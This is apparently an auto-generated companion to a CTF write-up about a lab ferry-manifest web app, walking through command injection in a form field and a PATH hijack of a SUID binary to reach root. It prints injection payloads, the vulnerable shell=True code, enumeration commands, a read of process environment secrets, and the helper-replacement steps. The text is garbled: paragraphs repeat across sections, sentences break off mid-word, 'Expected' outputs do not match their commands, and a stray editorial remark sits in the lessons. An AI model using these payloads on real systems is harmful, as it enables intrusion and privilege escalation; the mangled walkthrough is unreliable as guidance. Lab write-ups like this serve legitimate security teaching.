# Gulltown Ferry Manifest System: Command Injection to Root via PATH Hijack

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-64F5DA19CECEA247`
> Repository: jeremymungai/dojo.africahackon-ctfs-writeups-
> Original path: 2026-11-gulltown-ferry/writeup.md
> Source: https://github.com/jeremymungai/dojo.africahackon-ctfs-writeups-/blob/8dc6dddce50c2e92eb069b17cb4fb0a9b390eeb9/2026-11-gulltown-ferry/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** AfricaHackon Dojo (private lab)
**Difficulty:** easy

## Description

The target runs inside a private CTF network reachable only over OpenVPN. After connecting the tunnel (sudo openvpn config.ovpn), the tunnel interface confirms access: Command anatomy: ip a: lists every network interface on the machine. show tun0: filter to just the VPN tunnel interface. inet {target_ip}/24: our IP *inside* the lab network. This line is the proof that the tunnel exists. No tunnel, no target.

## Concept

The target runs inside a private CTF network reachable only over OpenVPN. After connecting the tunnel (sudo openvpn config.ovpn), the tunnel interface confirms access: Command anatomy: ip a: lists every network interface on the machine. show tun0: filter to just the VPN tunnel interface. inet {target_ip}/24: our IP *inside* the lab network. This line is the proof that the tunnel exists. No tunnel, no target.

## Objective

Reproduce the documented solution for Gulltown Ferry Manifest System: Command Injection to Root via PATH Hijack and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Lab Overview
- Reconnaissance
- Reconnaissance (command 2)
- Command Injection

## Tools

nmap, curl, python, strings, file

## Phases

### analysis: Lab Overview

The target runs inside a private CTF network reachable only over OpenVPN. After connecting the tunnel (sudo openvpn config.ovpn), the tunnel interface confirms access: Command anatomy: ip a: lists every network interface on the machine. show tun0: filter to just the VPN tunnel interface. inet {target_ip}/24: our IP *inside* the lab network. This line is the proof that the tunnel exists. No tunnel, no target.

```bash
ip a show tun0
3: tun0:  mtu 1500
    inet {target_ip}/24 scope global tun0
```

**Expected:** show tun0: filter to just the VPN tunnel interface.

### recon: Reconnaissance

Command anatomy: nmap: the port scanner. It connects to many ports on a target and reports which ones answer. {target_ip}: the target machine. Pn: "assume the host is up, skip the ping". Without this, nmap first sends liveness pings and gives up entirely if they're ignored. Many hosts drop pings, and that turns into a false "all 1000 ports closed" result. -Pn removes that failure mode. One open port. The "upnp" label is just Nmap's default guess for port 5000 based on the port number; it never a

```bash
nmap -Pn {target_ip}
Starting Nmap 7.95
Host is up (0.64s latency).
Not shown: 999 closed tcp ports (reset)
PORT     STATE SERVICE
5000/tcp open  upnp
```

**Expected:** returns at that URL: same as a browser, but visible in the terminal and scriptable.

### recon: Reconnaissance (command 2)

Command anatomy: nmap: the port scanner. It connects to many ports on a target and reports which ones answer. {target_ip}: the target machine. Pn: "assume the host is up, skip the ping". Without this, nmap first sends liveness pings and gives up entirely if they're ignored. Many hosts drop pings, and that turns into a false "all 1000 ports closed" result. -Pn removes that failure mode. One open port. The "upnp" label is just Nmap's default guess for port 5000 based on the port number; it never a

```bash
curl http://{target_ip}:5000
Gulltown Ferry Manifest System
Dockmaster's note: weight validation now runs through the new
weight-calc utility ... If a submission's validation output looks odd, check the
cargo description field for unusual characters before escalating to IT.
```

**Expected:** returns at that URL: same as a browser, but visible in the terminal and scriptable.

### exploitation: Command Injection

First, the app working normally, so we know what "normal" looks like before breaking it: The app builds its validation command like this (confirmed later by reading the source): User input is glued into a command string handed to a shell. The shell is the program that actually executes commands on Linux, and it treats some characters as instructions. The semicolon means "run what came before, then run what comes after". So the weight field is not just data: it is a second command waiting to happ

```python
cmd = f"/opt/gulltown/weight-calc.sh '{cargo_desc}' {weight}"
subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
```

**Expected:** OK: crates of fish (400 kg) within standard limits.
uid=1000(ferry) gid=1000(ferry) groups=1000(ferry)

### exploitation: Command Injection (command 2)

First, the app working normally, so we know what "normal" looks like before breaking it: The app builds its validation command like this (confirmed later by reading the source): User input is glued into a command string handed to a shell. The shell is the program that actually executes commands on Linux, and it treats some characters as instructions. The semicolon means "run what came before, then run what comes after". So the weight field is not just data: it is a second command waiting to happ

```bash
curl -X POST http://{target_ip}:5000/submit \
    -d "cargo_desc=crates of fish" \
    -d "weight=400; id" \
    -d "handling_notes=none"
```

**Expected:** OK: crates of fish (400 kg) within standard limits.
uid=1000(ferry) gid=1000(ferry) groups=1000(ferry)

### exploitation: Command Injection (command 3)

First, the app working normally, so we know what "normal" looks like before breaking it: The app builds its validation command like this (confirmed later by reading the source): User input is glued into a command string handed to a shell. The shell is the program that actually executes commands on Linux, and it treats some characters as instructions. The semicolon means "run what came before, then run what comes after". So the weight field is not just data: it is a second command waiting to happ

```bash
weight=400; ls /home/ferry
user.txt
```

**Expected:** OK: crates of fish (400 kg) within standard limits.
uid=1000(ferry) gid=1000(ferry) groups=1000(ferry)

### privilege_escalation: Privilege Escalation: Enumeration

ferry is a low-power account and the root flag sits in /root, readable only by root. The question is now: what does this user get to run *as root*? Command anatomy: sudo: lets an authorized user run commands as root. Suspect #1 in any privesc: a single passwordless sudo rule on the wrong binary is often an instant win. n: "non-interactive". Never ask for a password; give up instead. Our commands execute inside the web app with a 10 second timeout and no terminal, so a password prompt would just

```bash
weight=400; sudo -n -l 2>&1
/bin/sh: 1: sudo: not found
```

**Expected:** -rwsr-xr-x 1 root root 16072 /usr/local/bin/manifest-stamp
...
PATH=/opt/gulltown/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

drwxr-xr-x 1 ferry ferry 4096 /opt/gulltown/bin     <- directory: ferry-owned
-rwxr-xr-x 1 root  root 15968 stamp-helper         <- file: root-owned

### privilege_escalation: Privilege Escalation: Enumeration (command 2)

ferry is a low-power account and the root flag sits in /root, readable only by root. The question is now: what does this user get to run *as root*? Command anatomy: sudo: lets an authorized user run commands as root. Suspect #1 in any privesc: a single passwordless sudo rule on the wrong binary is often an instant win. n: "non-interactive". Never ask for a password; give up instead. Our commands execute inside the web app with a 10 second timeout and no terminal, so a password prompt would just

```bash
weight=400; find / -perm -4000 -type f 2>/dev/null
/usr/bin/mount
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/umount
/usr/bin/su
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/gpasswd
/usr/local/bin/manifest-stamp
```

**Expected:** -rwsr-xr-x 1 root root 16072 /usr/local/bin/manifest-stamp
...
PATH=/opt/gulltown/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

drwxr-xr-x 1 ferry ferry 4096 /opt/gulltown/bin     <- directory: ferry-owned
-rwxr-xr-x 1 root  root 15968 stamp-helper         <- file: root-owned

### privilege_escalation: Privilege Escalation: Enumeration (command 3)

ferry is a low-power account and the root flag sits in /root, readable only by root. The question is now: what does this user get to run *as root*? Command anatomy: sudo: lets an authorized user run commands as root. Suspect #1 in any privesc: a single passwordless sudo rule on the wrong binary is often an instant win. n: "non-interactive". Never ask for a password; give up instead. Our commands execute inside the web app with a 10 second timeout and no terminal, so a password prompt would just

```bash
weight=400; strings /usr/local/bin/manifest-stamp | grep GLIBC
printf@GLIBC_2.2.5
perror@GLIBC_2.2.5
execvp@GLIBC_2.2.5
```

**Expected:** -rwsr-xr-x 1 root root 16072 /usr/local/bin/manifest-stamp
...
PATH=/opt/gulltown/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

drwxr-xr-x 1 ferry ferry 4096 /opt/gulltown/bin     <- directory: ferry-owned
-rwxr-xr-x 1 root  root 15968 stamp-helper         <- file: root-owned

### analysis: The PATH Hijack

Failed attempt first, because it taught the most. My very first move was to write the planted helper straight over the root-owned original, and the box refused: Same directory I own, same command, refused. The reason is one of the best Linux permission lessons on this box, and it is spelled out in the anatomy below: > opens an existing file for writing and checks the *file's* permissions, while creating a brand new file checks the *directory's*. Moving the old file aside first flips which rule a

```bash
weight=400; strings /proc/self/environ | grep -i flag
FLAG_USER=<REDACTED_FLAG>
FLAG_ROOT=<REDACTED_FLAG>
```

**Expected:** /bin/sh: 1: cannot create /opt/gulltown/bin/stamp-helper: Permission denied
chmod: changing permissions of '/opt/gulltown/bin/stamp-helper': Operation not permitted
...
$ weight=400; mv /opt/gulltown/bin/stamp-helper /opt/gulltown/bin/stamp-helper.bak; \
    printf '#!/bin/sh\n/bin/id\n' > /opt/gulltown/bin/stamp-helper; \
    chmod 755 /opt/gulltown/bin/stamp-helper
$ /usr/local/bin/manifest-stamp 1f999bbc
uid=1000(ferry) gid=1000(ferry) groups=1000(ferry)
...
$ weight=400; ln -sf /bin/id /opt/gulltown/bin/stamp-helper
$ /usr/local/bin/manifest-stamp 1f999bbc
uid=1000(ferry) gid=1000(ferry) euid=0(root) groups=1000(ferry)

## Lessons Learned

- Recon is cheap and decisive: one nmap scan plus one curl gave the full attack surface.
- Read what the app tells you. The dockmaster's note named the vulnerability in plain text.
- Command injection means untrusted input reaching a shell. The fix is *i dont understand this include the too technical part* subprocess.run([...])
- You own a directory, you own what loads from it. PATH hijacks need no write access to the
- opens and truncates an existing file, checking the file's permissions. Creating a new
- SUID plus script behaves differently from SUID plus binary. The kernel strips elevated
- Fail fast and surface errors: -m 5 on curl, -n on sudo, 2>&1 to merge stderr.
- Secrets in environment variables leak to every process that inherits them. Build-time

## Source

- Repository: `jeremymungai/dojo.africahackon-ctfs-writeups-`
- Path: `2026-11-gulltown-ferry/writeup.md`
- Commit: `8dc6dddce50c2e92eb069b17cb4fb0a9b390eeb9`
- URL: https://github.com/jeremymungai/dojo.africahackon-ctfs-writeups-/blob/8dc6dddce50c2e92eb069b17cb4fb0a9b390eeb9/2026-11-gulltown-ferry/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
